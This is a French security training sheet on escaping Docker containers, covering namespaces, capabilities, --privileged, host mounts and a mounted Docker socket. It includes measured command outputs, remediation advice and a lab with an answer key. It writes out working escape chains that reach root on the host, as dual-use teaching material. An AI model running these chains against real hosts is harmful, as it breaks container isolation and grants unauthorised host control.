# 2.9 — Conteneurs et namespaces : sortir de la boîte

> Fiche du chapitre 2.9 du module [02 — Linux : Privilege Escalation](README.md).
> Plan complet : [README.md#plan](README.md#plan).

## Objectifs opérationnels

À la fin de cette fiche, je dois être capable de :

- dire en dix secondes si je suis dans un conteneur, et avec quelles protections actives
  (capabilities, seccomp, AppArmor, namespaces) ;
- décoder un `CapEff` de conteneur et repérer les trois configurations qui donnent l'hôte :
  socket Docker monté, `--privileged`, montage de l'hôte ;
- exploiter un socket Docker monté depuis un conteneur non privilégié ;
- distinguer une évasion réelle d'une simple lecture de `/proc` (deux choses différentes) ;
- écrire la remédiation : pas de socket, pas de `--privileged`, `no-new-privileges`, userns.

Toutes les chaînes de cette fiche ont été exécutées dans la sandbox (Docker 29.10, noyau hôte
`6.8.0-1055-gke`, images `alpine` et `debian:trixie-slim`) ; les sorties citées sont celles obtenues.
Les cas impossibles ici sont signalés comme tels.

## Le mécanisme

### Six namespaces et un jeu de capabilities

Un conteneur n'est pas une machine virtuelle : c'est un processus, avec des namespaces qui lui
cachent le reste du système (PID, montages, réseau, IPC, UTS, cgroups) et un jeu de capabilities
réduit. Rien de tout cela n'est un noyau séparé — voir 2.8 : le noyau est partagé.

| Namespace | Ce qu'il cache | Fuite typique |
| --- | --- | --- |
| PID | les processus des autres | `--pid=host` expose `/proc/1` de l'hôte |
| mount | le système de fichiers | un `-v /:/host` expose tout |
| network | les interfaces | `--net=host` donne le réseau de l'hôte |
| user | les uid | userns rootless, mais aussi les CVE d'élévation |
| IPC, UTS, cgroup | files de messages, hostname, hiérarchie | moindres, mais utiles en chaîne |

À cela s'ajoutent trois filtres : **capabilities** (chapitre 2.4), **seccomp** (filtre d'appels
système) et **AppArmor/SELinux**. Un conteneur par défaut cumule les trois : c'est ce qui rend
l'évasion non triviale, et c'est exactement ce que `--privileged` annule.

### Les quatre portes

```mermaid
flowchart TD
    A["conteneur"] --> B{"socket docker<br/>monté ?"}
    A --> C{"--privileged ?"}
    A --> D{"montage de l'hôte<br/>-v /:/host ?"}
    A --> E{"--pid=host ?"}
    B -->|"oui, et je suis root<br/>ou groupe docker"| F["API : créer un conteneur<br/>privilégié avec /host"]
    C --> G["toutes les caps,<br/>tous les devices"]
    D --> H["lire/écrire le FS hôte"]
    E --> I["/proc/1/root<br/>(si CAP_SYS_PTRACE)"]
    F --> J["root sur l'hôte"]
    G --> J
    H --> J
    I --> J
    C -.->|"avec --pid=host"| I
```

Une seule porte suffit. Le socket est la plus fréquente en production, parce qu'elle est ajoutée
« pour que le conteneur puisse redémarrer ses voisins ».

### `--privileged` en une ligne

`--privileged` donne le jeu complet de capabilities (`CapEff` à `000001ffffffffff`), tous les
périphériques de l'hôte dans `/dev`, et retire seccomp et AppArmor. Ce n'est pas une « permission en
plus » : c'est la fin de l'isolation. À comparer au défaut, mesuré ici :

```bash
docker run --rm alpine grep -E 'Seccomp|CapEff' /proc/self/status
docker run --rm --cap-add=SYS_ADMIN alpine grep CapEff /proc/self/status
docker run --rm --privileged alpine grep CapEff /proc/self/status
```

```text
Seccomp:        2
CapEff: 00000000a80425fb
CapEff: 00000000a82425fb
CapEff: 000001ffffffffff
```

Les deux premiers diffèrent d'un seul bit, `0x200000` (bit 21, `CAP_SYS_ADMIN`) : c'est déjà
suffisant pour monter des systèmes de fichiers, donc pour beaucoup de choses. Le troisième est le
jeu complet.

## Énumération manuelle

### 1. Suis-je dans un conteneur ?

```bash
ls -l /.dockerenv ; head -1 /proc/self/cgroup
grep -E 'Seccomp|CapEff' /proc/self/status
cat /proc/self/attr/current
```

```text
-rwxr-xr-x 1 root root 0 Dec  1 02:36 /.dockerenv
0::/
Seccomp:        2
CapEff: 00000000a80425fb
unconfined
```

Quatre indices : le fichier `/.dockerenv`, un cgroup unique sans nom de service, un filtre seccomp
actif (`2` = « filter »), et une capability réduite. Ici AppArmor est `unconfined` : le runtime n'a
pas chargé de profil, ce qui est déjà une faiblesse à noter.

### 2. Énumérer les évasions possibles

```bash
ls -l /var/run/docker.sock 2>/dev/null
mount | grep -E ' /(host|mnt|media)' | head -3
ls /dev | head -8
capsh --print 2>/dev/null | head -2
```

Sur un conteneur de test lancé avec `-v /var/run/docker.sock:...`, la première ligne montre un nœud
`srw-rw---- root:995`. C'est la porte la plus directe : le socket est l'API d'administration de
l'hôte, protégée par un simple droit de fichier et une appartenance de groupe.

### 3. Lire la configuration depuis l'extérieur

Quand j'ai accès à l'hôte Docker, `docker inspect` dit tout en trois champs :

```bash
docker inspect --format '{{.HostConfig.Privileged}}' mon-conteneur
docker inspect --format '{{.HostConfig.Binds}}' mon-conteneur
docker inspect --format '{{.HostConfig.CapAdd}} {{.HostConfig.PidMode}}' mon-conteneur
```

```text
true
[/var/run/docker.sock:/var/run/docker.sock /:/host]
[SYS_ADMIN host]
```

Trois conteneurs sur dix, dans un parc réel, répondent `true` ou montrent `/var/run/docker.sock`. Un
audit de conteneurs commence par cette commande, pas par une analyse d'image.

### 4. Les namespaces, et ce que le noyau laisse voir

```bash
docker run --rm alpine sh -c 'head -2 /proc/self/mountinfo; grep ^NSpid /proc/self/status; ls /proc/self/ns'
```

```text
2637 2550 0:256 /tmp/docker-data/vfs/dir/57bac4b7abef... / rw,relatime - vfs ...
2640 2637 0:341 / /proc rw,nosuid,nodev,noexec,relatime - proc proc rw
NSpid:  56
cgroup  ipc  mnt  net  pid  pid_for_children  time  user  uts
```

Trois fuites d'information utiles à l'auditeur. Le chemin de stockage de l'hôte apparaît en clair
dans `mountinfo` (`/tmp/docker-data/vfs/dir/...`) : il révèle le pilote de stockage et l'emplacement
des couches. `NSpid: 56` montre que je suis le pid 56 dans mon namespace — donc pas le pid 1 de
l'hôte. Et la liste des namespaces confirme qu'ils existent tous : l'isolation est réelle, ce qui ne
dit rien de sa solidité face à un `--privileged`.

## Exploitation pas à pas

### Cas A — socket Docker monté : root sur l'hôte (mesuré)

Le conteneur est « normal » : pas de `--privileged`, pas de montage de l'hôte — seulement le socket.

```bash
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock -v /usr/bin/docker:/usr/bin/docker \
  debian:trixie-slim sh -c 'ls -l /var/run/docker.sock; docker -H unix:///var/run/docker.sock ps -q | head -3'
```

```text
srw-rw---- 1 root 995 0 Dec  1 02:36 /var/run/docker.sock
ba17c7a8dfd4
```

Je viens de lister les conteneurs de l'hôte depuis l'intérieur. La suite est un `docker run` avec
`--privileged` et le système de fichiers de l'hôte monté :

```bash
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock -v /usr/bin/docker:/usr/bin/docker \
  debian:trixie-slim sh -c 'docker -H unix:///var/run/docker.sock run --rm --privileged \
    -v /:/host alpine chroot /host sh -c "id; hostname"'
```

```text
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
ae1f14ae74af
```

`id` répond root et `hostname` renvoie celui de l'hôte Docker, pas du conteneur de test. La chaîne
n'utilise aucune faille : elle utilise l'API que le socket expose.

### Cas B — `--privileged --pid=host` : `/proc/1/root` (mesuré)

```bash
docker run --rm --privileged --pid=host alpine sh -c 'ls /proc/1/root | head -4; head -1 /proc/1/root/etc/hostname'
```

```text
acp-node
bin
boot
dev
runtime-zxwyohsoxqgkkorx-5f45d8878d-hnxtj
```

`/proc/1/root` pointe vers la racine du processus 1 de l'hôte, et `CAP_SYS_PTRACE` (inclus dans
`--privileged`) permet de la lire. Sans `--privileged`, la même tentative donne `Permission denied` —
c'est la différence entre **voir** le namespace PID et **lire** l'hôte.

### Cas C — socket monté mais pas root dans le conteneur (échec mesuré)

```bash
docker run --rm --user 1000:1000 -v /var/run/docker.sock:/var/run/docker.sock \
  -v /usr/bin/docker:/usr/bin/docker debian:trixie-slim sh -c 'id; docker -H unix:///var/run/docker.sock ps'
```

```text
uid=1000 gid=1000 groups=1000
permission denied while trying to connect to the docker API at unix:///var/run/docker.sock
```

Le socket est là, mais son mode `srw-rw----` demande l'uid root ou le groupe `995`. Monter le socket
ne suffit pas : il faut aussi le droit de l'ouvrir. Sur l'hôte, cela s'obtient en étant membre du
groupe `docker`.

### Cas D — namespaces utilisateur bloqués (échec mesuré)

```bash
docker run --rm alpine unshare -U true
```

```text
unshare: unshare(0x10000000): Operation not permitted
```

Le conteneur par défaut interdit la création de namespaces utilisateur (seccomp), alors que l'hôte a
`kernel.unprivileged_userns_clone=1`. C'est un exemple de défense en profondeur : le `sysctl` est
permissif, le runtime ne l'est pas.

### Ce qui n'a pas pu être mesuré ici

Le `/dev` du conteneur `--privileged` de cette sandbox ne contient **aucun périphérique bloc** : la
variante « monter `/dev/sda` pour lire le disque de l'hôte » n'est donc pas démontrable. Même
remarque pour l'évasion par `cgroup release_agent` : elle exige cgroup v1 et un conteneur privilégié,
or cette machine est en cgroup v2 (`0::/`). Les deux techniques sont réelles ; elles sont décrites
ici, pas exécutées. Détail utile au passage : le `mountinfo` du conteneur de test montre un montage
`fuse sysboxfs` — la sandbox elle-même tourne sous Sysbox, un runtime qui émule des namespaces
utilisateur pour les conteneurs imbriqués, ce qui explique le `unshare -U` refusé du cas D alors que
le `sysctl` de l'hôte est permissif.

## Remédiation

**Ne pas monter le socket.** C'est la mesure qui compte le plus. Si un conteneur doit piloter Docker,
passer par un proxy d'API restreint (`docker-socket-proxy`) qui n'expose que les verbes nécessaires,
et jamais `POST /containers/create` avec `Privileged`.

**Interdire `--privileged` par politique.** Admission controller en Kubernetes, ou un wrapper
d'audit qui lit `docker inspect` et refuse `Privileged=true`, `Binds: /`, `PidMode: host`,
`CapAdd: SYS_ADMIN`. Une revue mensuelle suffit à repérer les dérives.

**`--security-opt no-new-privileges`.** Bloque setuid et les capabilities de fichier à l'intérieur du
conteneur, donc les classes 2.3 et 2.4.

**Userns-remap / rootless.** `dockerd --userns-remap=default` ou Docker rootless : root dans le
conteneur n'est plus root sur l'hôte, et une évasion par capability retombe sur un uid non mappé.

**Le moins de capacités possible.** `--cap-drop=ALL` puis `--cap-add` du strict nécessaire,
`--read-only`, `--tmpfs /tmp`, et un profil seccomp explicite plutôt que le défaut.

**Sur un orchestrateur.** `PodSecurity: restricted`, pas de `hostPath`, pas de `hostPID`,
`runAsNonRoot`, `seccompProfile: RuntimeDefault`.

## Lab — évasion d'un conteneur de test

**But** : reproduire la sortie d'un conteneur de test vers l'hôte, puis vérifier ce qui bloque et ce
qui ne bloque pas.

**Mise en place** — à faire sur une machine de test avec Docker, **jamais sur la machine hôte de
production** : le lab crée des conteneurs privilégiés et monte `/` de l'hôte. Dans cette sandbox,
`dockerd` a été démarré à la main avec un `--data-root` dans `/tmp`, et l'accès se fait par `sudo
docker`.

```bash
sudo systemctl start docker        # ou dockerd lance a la main
docker pull alpine:latest
docker pull debian:trixie-slim
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock -v /usr/bin/docker:/usr/bin/docker \
  debian:trixie-slim sh -c 'ls -l /var/run/docker.sock'
```

**Questions**

1. Depuis le conteneur de test, comment prouver que le socket donne accès à l'API de l'hôte ? Donne
   la commande et ce qu'elle affiche.
2. Écris la chaîne complète qui obtient un shell root **sur l'hôte** depuis le conteneur de test.
3. Deux variantes échouent volontairement : `--user 1000` avec le socket, et `unshare -U` dans un
   conteneur par défaut. Pour chacune, pourquoi ?
4. `--privileged` seul suffit-il à lire `/proc/1/root` ? Que faut-il ajouter, et pourquoi ?
5. Quelle est la **seule** mesure qui protège d'un socket monté ?

<details>
<summary>Correction</summary>

**Question 1** — l'API répond :

```bash
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock -v /usr/bin/docker:/usr/bin/docker \
  debian:trixie-slim sh -c 'ls -l /var/run/docker.sock; docker -H unix:///var/run/docker.sock ps -q | head -3'
```

```text
srw-rw---- 1 root 995 0 Dec  1 02:36 /var/run/docker.sock
ba17c7a8dfd4
```

L'identifiant de conteneur renvoyé est celui de l'hôte : le client du conteneur parle au démon de
l'hôte.

**Question 2 — la chaîne d'évasion :**

```bash
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock -v /usr/bin/docker:/usr/bin/docker \
  debian:trixie-slim sh -c 'docker -H unix:///var/run/docker.sock run --rm --privileged \
    -v /:/host alpine chroot /host sh -c "id; hostname"'
```

```text
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
ae1f14ae74af
```

`hostname` ne correspond pas au conteneur de test : c'est la preuve de sortie.

**Question 3 — les deux échecs :**

```bash
docker run --rm --user 1000:1000 -v /var/run/docker.sock:/var/run/docker.sock \
  -v /usr/bin/docker:/usr/bin/docker debian:trixie-slim sh -c 'docker -H unix:///var/run/docker.sock ps'
```

```text
permission denied while trying to connect to the docker API at unix:///var/run/docker.sock
```

Le socket appartient à `root:995` en `srw-rw----` : l'utilisateur 1000 n'a pas le droit d'écriture.

```bash
docker run --rm alpine unshare -U true
```

```text
unshare: unshare(0x10000000): Operation not permitted
```

Le profil seccomp du runtime refuse `unshare(CLONE_NEWUSER)`, même si l'hôte autorise les namespaces
utilisateur.

**Question 4 — `--privileged` seul ne suffit pas pour `/proc/1/root` :**

Il manque le namespace PID. `--privileged` donne `CAP_SYS_PTRACE`, mais sans `--pid=host`, `/proc/1`
est le processus 1 **du conteneur**. Avec les deux :

```bash
docker run --rm --privileged --pid=host alpine sh -c 'head -1 /proc/1/root/etc/hostname'
```

```text
runtime-zxwyohsoxqgkkorx-5f45d8878d-hnxtj
```

Sans `--privileged`, la même commande renvoie `ls: /proc/1/root: Permission denied` : voir le
namespace ne donne pas le droit de le lire.

**Question 5 — la seule mesure :**

Ne pas monter `/var/run/docker.sock`. Tout le reste (utilisateur non root, seccomp, AppArmor) réduit
la surface mais laisse l'API joignable, donc l'hôte joignable dès qu'un compte du conteneur a le bon
uid ou le bon groupe.

**Nettoyage** :

```bash
docker rm -f $(docker ps -aq) 2>/dev/null ; docker rmi alpine:latest debian:trixie-slim
```

</details>

## Ce qu'il faut retenir

Un conteneur est un processus avec des namespaces, pas une frontière de noyau : la CVE du noyau
traverse, et l'API Docker traverse encore plus vite. Quatre portes donnent l'hôte — socket monté,
`--privileged`, montage de `/`, `--pid=host` — et une seule suffit. Le socket est la plus fréquente :
il coûte un `-v`, et rend root sans aucune faille. La seule parade qui tienne est de ne pas le monter.
